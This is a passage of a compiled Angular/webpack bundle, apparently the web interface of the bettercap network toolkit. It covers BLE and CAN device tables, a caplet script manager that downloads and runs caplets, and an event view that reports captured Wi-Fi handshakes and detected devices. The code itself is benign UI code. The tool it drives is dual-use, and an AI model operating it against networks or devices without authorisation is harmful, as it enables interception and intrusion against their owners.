        var uuid = $('#writeUUID').val();
        var data = $('#writeData').val();
        $('#writeModal').modal('hide');
        this.api.cmd("ble.write " + mac + " " + uuid + " " + data);
    };
    BleTableComponent.prototype.update = function (session) {
        this.currScan = this.api.module('ble.recon').state.scanning;
        // freeze the interface while the user is doing something
        if ($('.menu-dropdown').is(':visible'))
            return;
        var devices = session.ble['devices'];
        if (devices.length == 0)
            this.currDev = null;
        this.sortService.sort(devices, this.sort);
        this.devices = devices;
        if (this.currDev != null) {
            for (var i = 0; i < this.devices.length; i++) {
                var dev = this.devices[i];
                if (dev.mac == this.currDev.mac) {
                    this.currDev = dev;
                    break;
                }
            }
        }
    };
    BleTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-ble-table',
            template: __webpack_require__(/*! ./ble-table.component.html */ "./src/app/components/ble-table/ble-table.component.html"),
            styles: [__webpack_require__(/*! ./ble-table.component.scss */ "./src/app/components/ble-table/ble-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], BleTableComponent);
    return BleTableComponent;
}());



/***/ }),

/***/ "./src/app/components/can-table/can-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/can-table/can-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"table-responsive\">\n  <table class=\"table table-dark table-sm\">\n    <thead>\n      <tr>\n        <th width=\"1%\" sortable-column=\"name\" sort-direction=\"asc\">Name</th>\n        <th>Description</th>\n        <th width=\"1%\" sortable-column=\"frames\">Frames</th>\n        <th width=\"1%\" sortable-column=\"read\">Read</th>\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\n      </tr>\n    </thead>\n    <tbody>\n\n      <tr *ngIf=\"devices.length == 0\">\n        <td colspan=\"4\" align=\"center\">\n          <i>empty</i>\n        </td>\n      </tr>\n\n      <tr *ngFor=\"let device of devices | search: omnibar.query\" [class.alive]=\"device | alive:5000\">\n        <td class=\"nowrap\">\n          {{ device.name }}\n        </td>\n        <td>\n          {{ device.description ? device.description : ''}}\n        </td>\n        <td class=\"nowrap\">\n          {{ device.frames }}\n        </td>\n        <td class=\"nowrap\">\n          {{ device.read | size }}\n        </td>\n        <td class=\"nowrap time\">{{ device.last_seen | date: 'HH:mm:ss' }}</td>\n      </tr>\n    </tbody>\n  </table>\n</div>"

/***/ }),

/***/ "./src/app/components/can-table/can-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/can-table/can-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.payload {\n  font-family: \"Roboto Mono\", monospace;\n  font-size: 0.8rem;\n  font-weight: 100;\n  padding: 0;\n  margin: 0;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvY2FuLXRhYmxlL2Nhbi10YWJsZS5jb21wb25lbnQuc2NzcyIsInNyYy9hcHAvY29tcG9uZW50cy9jYW4tdGFibGUvY2FuLXRhYmxlLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0kscUNBQUE7RUFDQSxpQkFBQTtFQUNBLGdCQUFBO0VBQ0EsVUFBQTtFQUNBLFNBQUE7QUNDSiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvY2FuLXRhYmxlL2Nhbi10YWJsZS5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIioucGF5bG9hZCB7XG4gICAgZm9udC1mYW1pbHk6ICdSb2JvdG8gTW9ubycsIG1vbm9zcGFjZTtcbiAgICBmb250LXNpemU6IC44cmVtO1xuICAgIGZvbnQtd2VpZ2h0OiAxMDA7XG4gICAgcGFkZGluZzogMDtcbiAgICBtYXJnaW46IDA7XG59XG4iLCIqLnBheWxvYWQge1xuICBmb250LWZhbWlseTogXCJSb2JvdG8gTW9ub1wiLCBtb25vc3BhY2U7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xuICBmb250LXdlaWdodDogMTAwO1xuICBwYWRkaW5nOiAwO1xuICBtYXJnaW46IDA7XG59Il19 */"

/***/ }),

/***/ "./src/app/components/can-table/can-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/can-table/can-table.component.ts ***!
  \*************************************************************/
/*! exports provided: CanTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "CanTableComponent", function() { return CanTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var CanTableComponent = /** @class */ (function () {
    function CanTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.devices = [];
        this.can = null;
        this.visibleMenu = "";
        this.sort = { field: 'name', direction: 'asc', type: '' };
        this.update(this.api.session.can['devices']);
    }
    CanTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session.can['devices']);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.devices, event);
        });
    };
    CanTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    CanTableComponent.prototype.update = function (devices) {
        this.can = this.api.module('can');
        this.devices = devices;
        this.sortService.sort(this.devices, this.sort);
    };
    CanTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-can-table',
            template: __webpack_require__(/*! ./can-table.component.html */ "./src/app/components/can-table/can-table.component.html"),
            styles: [__webpack_require__(/*! ./can-table.component.scss */ "./src/app/components/can-table/can-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], CanTableComponent);
    return CanTableComponent;
}());



/***/ }),

/***/ "./src/app/components/caplets/caplets.component.html":
/*!***********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.html ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"row\">\n  <div class=\"col-2 mod-nav\">\n    <div class=\"nav flex-column nav-pills\" id=\"v-pills-tab\" role=\"tablist\" aria-orientation=\"vertical\">\n\n      <a *ngIf=\"caplets.length == 0\" class=\"nav-link\">\n        Install \n      </a>\n\n      <a *ngIf=\"caplets.length > 0\" (click)=\"onUpdateAll()\" class=\"nav-link\" class=\"btn btn-sm btn-secondary\" style=\"margin:10px\">\n        <i class=\"fas fa-download\"></i>\n        Update All\n      </a>\n\n      <a \n         *ngFor=\"let cap of caplets | search: omnibar.query\" \n         (click)=\"curCap = cap; successMessage = ''; errorMessage = '';\"\n         class=\"nav-link\" [class.active]=\"curCap && curCap.name == cap.name\">\n        {{ cap.name.split('/').pop() }} <small class=\"text-muted\">{{ cap.size | size:0 }}</small>\n\n        <div *ngIf=\"curCap && curCap.name == cap.name && cap.scripts.length> 0\" style=\"padding-left:15px\">\n          <small *ngFor=\"let script of cap.scripts\" class=\"text-muted\">\n            {{ script.path.split('/').pop() }} {{ script.size | size:0 }}\n            <br/>\n          </small>\n        </div>\n      </a>\n      \n    </div>\n  </div>\n\n  <div class=\"col-10 mod-content\">\n    \n    <div *ngIf=\"caplets.length == 0\" class=\"container-fluid shadow-sm\">\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <p class=\"mod-description\">\n            No caplets installed so far.\n          </p>\n        </div>\n      </div>\n      <div class=\"row\">\n        <div class=\"col-12\">\n          <button type=\"button\" class=\"btn btn-warning\" (click)=\"api.cmd('caplets.update')\">\n            <i class=\"fas fa-download\"></i>\n            Install\n          </button>\n          <br/>\n          <br/>\n        </div>\n      </div>\n    </div>\n\n    <div *ngIf=\"successMessage\" class=\"alert alert-dismissable fade show alert-success\" role=\"alert\">\n      {{ successMessage }}\n      <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\n        <span aria-hidden=\"true\">&times;</span>\n      </button>\n    </div>\n\n    <div *ngIf=\"errorMessage\" class=\"alert alert-dismissable fade show alert-danger\" role=\"alert\">\n      {{ errorMessage }}\n      <button type=\"button\" class=\"close\" data-dismiss=\"alert\" aria-label=\"Close\">\n        <span aria-hidden=\"true\">&times;</span>\n      </button>\n    </div>\n\n    <div *ngFor=\"let item of curScripts()\" class=\"container-fluid shadow-sm\">\n      <div class=\"row\">\n        <div class=\"col-12\">\n\n          <div class=\"btn-group\" style=\"width:100%; margin-bottom:10px\" role=\"group\">\n            <button class=\"btn btn-sm btn-dark\" (click)=\"saveCaplet(item)\" ngbTooltip=\"Save caplet code.\">\n              <i class=\"fas fa-save\"></i>\n            </button>\n            <button *ngIf=\"item.path.indexOf('.cap') != -1\" class=\"btn btn-sm btn-dark\" (click)=\"runCaplet(item)\" ngbTooltip=\"Run this caplet.\">\n              <i class=\"fas fa-play\"></i>\n            </button>\n            <input \n                 type=\"text\" \n                 class=\"form-control form-control-sm param-input disabled\" \n                 style=\"width:100%\"\n                 value=\"{{ item.path }}\" disabled readonly/>\n          </div>\n\n          <textarea \n            rows=\"{{ item.code.length <= 30 ? item.code.length : 30 }}\" \n            id=\"capCode{{ item.index }}\"\n            name=\"capCode{{ item.index }}\"\n            class=\"form-control param-input caplet\" required>{{ item.code.join(\"\\n\") }}</textarea>\n\n          <br/>\n        </div>\n\n      </div>\n\n  </div>\n</div>\n"

/***/ }),

/***/ "./src/app/components/caplets/caplets.component.scss":
/*!***********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.scss ***!
  \***********************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.nav-link {\n  cursor: pointer;\n}\n\n.nav-pills .nav-link {\n  border-radius: none;\n  border: none;\n  color: #fff;\n  font-size: 15px;\n  background-color: #32383e;\n}\n\n.nav-pills .nav-link.active, .nav-pills .show > .nav-link {\n  border-radius: 0;\n  border: none;\n  color: #aaa;\n  background-color: #212529;\n}\n\n.mod-nav {\n  margin-right: 0;\n  padding-right: 0;\n}\n\np.mod-description {\n  font-size: 1rem;\n}\n\ndiv.mod-content {\n  padding-top: 12px;\n  background-color: #212529;\n  color: #fff;\n}\n\ninput.param-input {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #aaa;\n}\n\ntextarea.caplet {\n  font-family: \"Roboto Mono\", monospace;\n  font-weight: 100;\n  font-size: 0.8rem;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvY2FwbGV0cy9jYXBsZXRzLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2NhcGxldHMvY2FwbGV0cy5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNJLGVBQUE7QUNDSjs7QURFQTtFQUNJLG1CQUFBO0VBQ0EsWUFBQTtFQUNBLFdBQUE7RUFDQSxlQUFBO0VBQ0EseUJBQUE7QUNDSjs7QURFQTtFQUNJLGdCQUFBO0VBQ0EsWUFBQTtFQUNBLFdBQUE7RUFDQSx5QkFBQTtBQ0NKOztBREdBO0VBQ0ksZUFBQTtFQUNBLGdCQUFBO0FDQUo7O0FER0E7RUFDSSxlQUFBO0FDQUo7O0FER0E7RUFDSSxpQkFBQTtFQUNBLHlCQUFBO0VBQ0EsV0FBQTtBQ0FKOztBREdBO0VBQ0ksc0JBQUE7RUFDQSx5QkFBQTtFQUNBLFdBQUE7QUNBSjs7QURHQTtFQUNJLHFDQUFBO0VBQ0EsZ0JBQUE7RUFDQSxpQkFBQTtBQ0FKIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9jYXBsZXRzL2NhcGxldHMuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIqLm5hdi1saW5rIHtcbiAgICBjdXJzb3I6IHBvaW50ZXI7XG59XG5cbi5uYXYtcGlsbHMgLm5hdi1saW5rIHtcbiAgICBib3JkZXItcmFkaXVzOiBub25lO1xuICAgIGJvcmRlcjogbm9uZTtcbiAgICBjb2xvcjogI2ZmZjtcbiAgICBmb250LXNpemU6IDE1cHg7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogIzMyMzgzZTtcbn1cblxuLm5hdi1waWxscyAubmF2LWxpbmsuYWN0aXZlLCAubmF2LXBpbGxzIC5zaG93Pi5uYXYtbGluayB7XG4gICAgYm9yZGVyLXJhZGl1czogMDtcbiAgICBib3JkZXI6IG5vbmU7XG4gICAgY29sb3I6ICNhYWE7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogIzIxMjUyOTtcbn1cblxuXG4ubW9kLW5hdiB7XG4gICAgbWFyZ2luLXJpZ2h0OiAwO1xuICAgIHBhZGRpbmctcmlnaHQ6IDA7XG59XG5cbnAubW9kLWRlc2NyaXB0aW9uIHtcbiAgICBmb250LXNpemU6IDFyZW07XG59XG5cbmRpdi5tb2QtY29udGVudCB7XG4gICAgcGFkZGluZy10b3A6IDEycHg7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogIzIxMjUyOTtcbiAgICBjb2xvcjogI2ZmZjtcbn1cblxuaW5wdXQucGFyYW0taW5wdXQge1xuICAgIGJhY2tncm91bmQtY29sb3I6IzMzMzsgXG4gICAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTsgXG4gICAgY29sb3I6ICNhYWE7XG59XG5cbnRleHRhcmVhLmNhcGxldCB7XG4gICAgZm9udC1mYW1pbHk6ICdSb2JvdG8gTW9ubycsIG1vbm9zcGFjZTtcbiAgICBmb250LXdlaWdodDogMTAwO1xuICAgIGZvbnQtc2l6ZTogLjhyZW07XG59XG4iLCIqLm5hdi1saW5rIHtcbiAgY3Vyc29yOiBwb2ludGVyO1xufVxuXG4ubmF2LXBpbGxzIC5uYXYtbGluayB7XG4gIGJvcmRlci1yYWRpdXM6IG5vbmU7XG4gIGJvcmRlcjogbm9uZTtcbiAgY29sb3I6ICNmZmY7XG4gIGZvbnQtc2l6ZTogMTVweDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMyMzgzZTtcbn1cblxuLm5hdi1waWxscyAubmF2LWxpbmsuYWN0aXZlLCAubmF2LXBpbGxzIC5zaG93ID4gLm5hdi1saW5rIHtcbiAgYm9yZGVyLXJhZGl1czogMDtcbiAgYm9yZGVyOiBub25lO1xuICBjb2xvcjogI2FhYTtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzIxMjUyOTtcbn1cblxuLm1vZC1uYXYge1xuICBtYXJnaW4tcmlnaHQ6IDA7XG4gIHBhZGRpbmctcmlnaHQ6IDA7XG59XG5cbnAubW9kLWRlc2NyaXB0aW9uIHtcbiAgZm9udC1zaXplOiAxcmVtO1xufVxuXG5kaXYubW9kLWNvbnRlbnQge1xuICBwYWRkaW5nLXRvcDogMTJweDtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzIxMjUyOTtcbiAgY29sb3I6ICNmZmY7XG59XG5cbmlucHV0LnBhcmFtLWlucHV0IHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcbiAgY29sb3I6ICNhYWE7XG59XG5cbnRleHRhcmVhLmNhcGxldCB7XG4gIGZvbnQtZmFtaWx5OiBcIlJvYm90byBNb25vXCIsIG1vbm9zcGFjZTtcbiAgZm9udC13ZWlnaHQ6IDEwMDtcbiAgZm9udC1zaXplOiAwLjhyZW07XG59Il19 */"

/***/ }),

/***/ "./src/app/components/caplets/caplets.component.ts":
/*!*********************************************************!*\
  !*** ./src/app/components/caplets/caplets.component.ts ***!
  \*********************************************************/
/*! exports provided: CapletsComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "CapletsComponent", function() { return CapletsComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");





var CapletsComponent = /** @class */ (function () {
    function CapletsComponent(api, sortService, omnibar) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.caplets = [];
        this.successMessage = '';
        this.errorMessage = '';
        this.curTab = 0;
        this.curCap = null;
        this.update(this.api.session);
    }
    CapletsComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
    };
    CapletsComponent.prototype.ngOnDestroy = function () {
    };
    CapletsComponent.prototype.onUpdateAll = function () {
        if (confirm("This will download the new caplets from github and overwrite the previously installed ones, continue?")) {
            this.api.cmd('caplets.update');
        }
    };
    CapletsComponent.prototype.runCaplet = function (cap) {
        var _this = this;
        this.api.cmd("include " + cap.path, true).subscribe(function (val) {
            _this.successMessage = cap.path + ' executed.';
        }, function (error) {
            _this.errorMessage = error.error;
        }, function () { });
    };
    CapletsComponent.prototype.saveCaplet = function (cap) {
        var _this = this;
        var code = $('#capCode' + cap.index).val();
        this.api.writeFile(cap.path, code).subscribe(function (val) {
            _this.successMessage = cap.path + ' saved.';
        }, function (error) {
            _this.errorMessage = error.error;
        }, function () { });
    };
    CapletsComponent.prototype.curScripts = function () {
        if (!this.curCap)
            return [];
        this.curCap.index = 0;
        var files = [this.curCap];
        for (var i = 0; i < this.curCap.scripts.length; i++) {
            var script = this.curCap.scripts[i];
            script.index = i + 1;
            files.push(script);
        }
        return files;
    };
    CapletsComponent.prototype.capletNeedsUpdate = function (newCaplet, existingCaplet) {
        if (!existingCaplet)
            return true;
        if (newCaplet.size != existingCaplet.size)
            return true;
        if (newCaplet.code.length != existingCaplet.code.length)
            return true;
        for (var i = 0; i < newCaplet.code.length; i++) {
            if (newCaplet.code[i] !== existingCaplet.code[i])
                return true;
        }
        return false;
    };
    CapletsComponent.prototype.update = function (session) {
        for (var i = 0; i < session.caplets.length; i++) {
            var cap = session.caplets[i];
            if (!this.curCap || this.curCap.name == cap.name) {
                if (this.capletNeedsUpdate(cap, this.curCap))
                    this.curCap = cap;
                break;
            }
        }
        this.sortService.sort(session.caplets, {
            field: 'name',
            direction: 'desc',
            type: ''
        });
        this.session = session;
        this.caplets = session.caplets;
    };
    CapletsComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-caplets',
            template: __webpack_require__(/*! ./caplets.component.html */ "./src/app/components/caplets/caplets.component.html"),
            styles: [__webpack_require__(/*! ./caplets.component.scss */ "./src/app/components/caplets/caplets.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_3__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"]])
    ], CapletsComponent);
    return CapletsComponent;
}());



/***/ }),

/***/ "./src/app/components/event/event.component.html":
/*!*******************************************************!*\
  !*** ./src/app/components/event/event.component.html ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<span [ngSwitch]=\"true\" class=\"event-data\">\n  <span *ngSwitchCase=\"event.tag == 'endpoint.new'\">\n    Detected <strong>{{ data.ipv4 }}</strong>\n    <span *ngIf=\"data.alias\" class=\"badge badge-pill badge-secondary\" style=\"margin-left: 5px\">{{ data.alias }}</span>\n    {{ data.mac | uppercase }}\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'endpoint.lost'\">\n    Lost <strong>{{ data.ipv4 }}</strong> {{ data.mac | uppercase }}\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\n  </span>\n\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.probe'\">\n    Station <strong>{{ data.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\n    <span *ngIf=\"data.alias\" class=\"badge badge-pill badge-secondary\">{{ data.alias }}</span>\n    is probing for <strong>{{ data.essid }}</strong>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.handshake'\">\n    Captured handshake for station <strong>{{ data.station }}</strong>\n    connecting to AP <strong>{{ data.ap }}</strong>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.new'\">\n    Detected client\n    <strong>{{ data.Client.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.Client.vendor }}</span>\n    <span *ngIf=\"data.Client.alias\" class=\"badge badge-pill badge-secondary\">{{ data.Client.alias }}</span>\n    for AP <strong>{{ data.AP.mac | uppercase }}</strong>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'wifi.client.lost'\">\n    Lost client\n    <strong>{{ data.Client.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.Client.vendor }}</span>\n    <span *ngIf=\"data.Client.alias\" class=\"badge badge-pill badge-secondary\">{{ data.Client.alias }}</span>\n    for AP <strong>{{ data.AP.mac | uppercase }}</strong>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'wifi.ap.new'\">\n    Detected <strong>{{ data.hostname }}</strong>\n    {{ data.mac | uppercase }}\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\n    with <strong>{{ data.encryption }}</strong> encryption and {{ data.clients.length }} clients\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'wifi.ap.lost'\">\n    Lost <strong>{{ data.hostname }}</strong>\n    {{ data.mac | uppercase }}\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>\n  </span>\n\n  <span *ngSwitchCase=\"event.tag == 'ble.device.new'\">\n    Detected <strong>{{ data.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>:\n    <strong>flags</strong>: {{data.flags}},\n    <strong>connectable</strong>: {{data.connectable}}\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'ble.device.lost'\">\n    Lost <strong>{{ data.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>:\n    <strong>flags</strong>: {{data.flags}},\n    <strong>connectable</strong>: {{data.connectable}}\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'ble.device.disconnected'\">\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'ble.connection.timeout'\">\n    Timeout while connecting to <strong>{{ data.mac | uppercase }}</strong>\n    <span *ngIf=\"data.vendor\" class=\"badge badge-pill badge-dark\">{{ data.vendor }}</span>:\n    <strong>flags</strong>: {{data.flags}},\n    <strong>connectable</strong>: {{data.connectable}}\n  </span>\n\n  <span *ngSwitchCase=\"event.tag == 'hid.device.new'\">\n    Detected {{data.type}} HID device <strong>{{ data.address | uppercase }}</strong>\n  </span>\n  <span *ngSwitchCase=\"event.tag == 'hid.device.lost'\">\n    Lost {{data.type}} HID device <strong>{{ data.address | uppercase }}</strong>\n  </span>\n\n  <span *ngSwitchCase=\"event.tag == 'can.message'\">\n    <span *ngIf=\"data.Source && (data.Source | json) != '{}'\" class=\"badge badge-pill badge-dark\">\n      {{ data.Source.name }} &gt;\n    </span>\n    <span *ngIf=\"data.Name != ''\" class=\"badge badge-pill badge-warning\">\n      {{ data.Name }}\n    </span>\n    <span *ngIf=\"data.Signals && (data.Signals | json) != '{}'\">\n      <span *ngFor=\"let item of data.Signals | keyvalue\" style=\"margin-left:2px\">\n        {{ item.key }}: {{ item.value }}\n      </span>\n    </span>\n\n    <span *ngIf=\"data.Name == ''\" class=\"badge badge-pill badge-warning\">\n      &lt;0x{{ data.Frame.id.toString(16) }}&gt;\n    </span>\n    <span *ngIf=\"data.Name == ''\" class=\"badge badge-pill badge-dark\">\n      {{ data.Frame.data }}\n    </span>\n  </span>\n\n\n  <span *ngSwitchCase=\"event.tag == 'sys.log'\">\n    <strong>{{ logLevel(data.Level) }}</strong>: {{ data.Message | unbash }}\n  </span>\n\n  <span *ngSwitchCase=\"event.tag.indexOf('mod.') == 0\">\n    {{ data }}\n  </span>\n\n  <span *ngSwitchCase=\"event.tag.indexOf('net.sniff.') == 0\">\n    {{ data.message | unbash }}\n  </span>\n\n  <span *ngSwitchDefault>\n    <span *ngFor=\"let item of data | keyvalue\" style=\"margin-left:2px\">\n      <span *ngIf=\"(item.value | json) != '{}'\">\n        <strong>{{ item.key }}</strong>: {{ item.value }}\n      </span>\n    </span>\n  </span>\n\n</span>"

/***/ }),

/***/ "./src/app/components/event/event.component.scss":
/*!*******************************************************!*\
  !*** ./src/app/components/event/event.component.scss ***!
  \*******************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvZXZlbnQvZXZlbnQuY29tcG9uZW50LnNjc3MifQ== */"

/***/ }),

/***/ "./src/app/components/event/event.component.ts":
/*!*****************************************************!*\
  !*** ./src/app/components/event/event.component.ts ***!
  \*****************************************************/
/*! exports provided: EventComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "EventComponent", function() { return EventComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var EventComponent = /** @class */ (function () {
    function EventComponent() {
        this.logLevels = [
            "DEBUG",
            "INFO",
            "IMPORTANT",
            "WARNING",
            "ERROR",
            "FATAL"
        ];
    }
    Object.defineProperty(EventComponent.prototype, "data", {
        get: function () {
            return this.event.data;
        },
        enumerable: true,
        configurable: true
    });
    EventComponent.prototype.logLevel = function (level) {
        return this.logLevels[level];
    };
    tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Input"])(),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:type", Object)
    ], EventComponent.prototype, "event", void 0);
    EventComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'event-data',
            template: __webpack_require__(/*! ./event.component.html */ "./src/app/components/event/event.component.html"),
